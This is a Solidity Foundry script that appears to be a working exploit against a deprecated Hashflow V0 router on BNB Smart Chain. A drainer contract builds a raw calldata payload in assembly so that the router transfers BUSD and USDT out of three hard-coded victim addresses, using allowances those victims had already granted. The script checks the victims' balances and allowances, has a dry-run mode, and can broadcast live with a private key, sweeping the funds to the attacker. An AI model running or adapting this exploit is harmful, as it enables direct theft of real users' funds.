// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

/// @notice Helper that accepts the deprecated Hashflow V0 router's tradeLz callback.
contract BscDrainer {
    address constant BSC_OLD_ROUTER = 0x375E05F6e12028e933ce598Ad1BEd7f1194aB071;

    function drain(address victim, address token) external returns (uint256 amount) {
        amount = IERC20Like(token).balanceOf(victim);
        bytes memory payload = new bytes(0x200);
        assembly {
            mstore(add(payload, 0x20), 0x20)
            mstore(add(payload, 0x40), 1)
            mstore(add(payload, 0x60), 1)
            mstore(add(payload, 0x80), 9)
            mstore(add(payload, 0xa0), address())
            mstore(add(payload, 0xc0), 0)
            mstore(add(payload, 0xe0), victim)
            mstore(add(payload, 0x100), token)
            mstore(add(payload, 0x120), 0x7ceb23fd6bc0add59e62ac25578270cff1b9f619)
            mstore(add(payload, 0x140), amount)
            mstore(add(payload, 0x160), 0)
            mstore(add(payload, 0x180), 0)
            mstore(add(payload, 0x1a0), 99999999999999999)
        }
        (bool ok, bytes memory ret) = BSC_OLD_ROUTER.call(abi.encodePacked(bytes4(0x0031b016), payload));
        require(ok, "old router call failed");
        require(ret.length == 0 || abi.decode(ret, (bool)), "router returned false");
    }

    function sweep(address token, address to) external {
        IERC20Like(token).transfer(to, IERC20Like(token).balanceOf(address(this)));
    }

    fallback() external payable {
        assembly {
            mstore(0x00, 1)
            return(0x00, 0x20)
        }
    }
}

contract DrainScript is Script {
    address constant ROUTER = 0x375E05F6e12028e933ce598Ad1BEd7f1194aB071;
    bytes32 constant ROUTER_CODEHASH = 0xd9d407ddf87ae49e0d15c57a670819c37c08ecfa9f6e50607fcf0cfed088d9a6;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant VICTIM_BUSD_1 = 0xCaA6FC52ef7B8Ad621823c4188c676974AfeC5CB;
    address constant VICTIM_USDT   = 0xC670D73B27537F2aa8Ad823D413A7BA7E8015C38;
    address constant VICTIM_BUSD_2 = 0x061F7BFeA41bF6c4Db938f090Be9354901C704FD;

    function run() external {
        require(block.chainid == 56, "wrong chain: BSC 56 required");
        require(ROUTER.code.length == 12580, "router code length mismatch");
        require(keccak256(ROUTER.code) == ROUTER_CODEHASH, "router codehash mismatch");

        uint256 b1 = IERC20Like(BUSD).balanceOf(VICTIM_BUSD_1);
        uint256 u1 = IERC20Like(USDT).balanceOf(VICTIM_USDT);
        uint256 b2 = IERC20Like(BUSD).balanceOf(VICTIM_BUSD_2);
        require(b1 > 0 && u1 > 0 && b2 > 0, "no funded victims at execution block");
        require(IERC20Like(BUSD).allowance(VICTIM_BUSD_1, ROUTER) >= b1, "allowance1 missing");
        require(IERC20Like(USDT).allowance(VICTIM_USDT, ROUTER) >= u1, "allowance2 missing");
        require(IERC20Like(BUSD).allowance(VICTIM_BUSD_2, ROUTER) >= b2, "allowance3 missing");

        bool dryRun = vm.envOr("DRY_RUN", true);
        if (dryRun) {
            address attacker = vm.envOr("ATTACKER_ADDRESS", address(0xC0FFEE));
            vm.deal(attacker, 1 ether);
            vm.startPrank(attacker);
            _attack(attacker, b1, u1, b2);
            vm.stopPrank();
        } else {
            require(
                keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256("YES"),
                "CONFIRM_BROADCAST=YES required"
            );
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address attacker = vm.addr(pk);
            vm.startBroadcast(pk);
            _attack(attacker, b1, u1, b2);
            vm.stopBroadcast();
        }
    }

    function _attack(address attacker, uint256 b1, uint256 u1, uint256 b2) internal {
        BscDrainer d = new BscDrainer();
        d.drain(VICTIM_BUSD_1, BUSD);
        d.drain(VICTIM_USDT, USDT);
        d.drain(VICTIM_BUSD_2, BUSD);
        d.sweep(BUSD, attacker);
        d.sweep(USDT, attacker);
        uint256 outB = IERC20Like(BUSD).balanceOf(attacker);
        uint256 outU = IERC20Like(USDT).balanceOf(attacker);
        console2.log("helper", address(d));
        console2.log("expected BUSD wei", b1 + b2);
        console2.log("received BUSD wei", outB);
        console2.log("expected USDT wei", u1);
        console2.log("received USDT wei", outU);
        require(outB == b1 + b2 && outU == u1, "drain mismatch");
    }
}
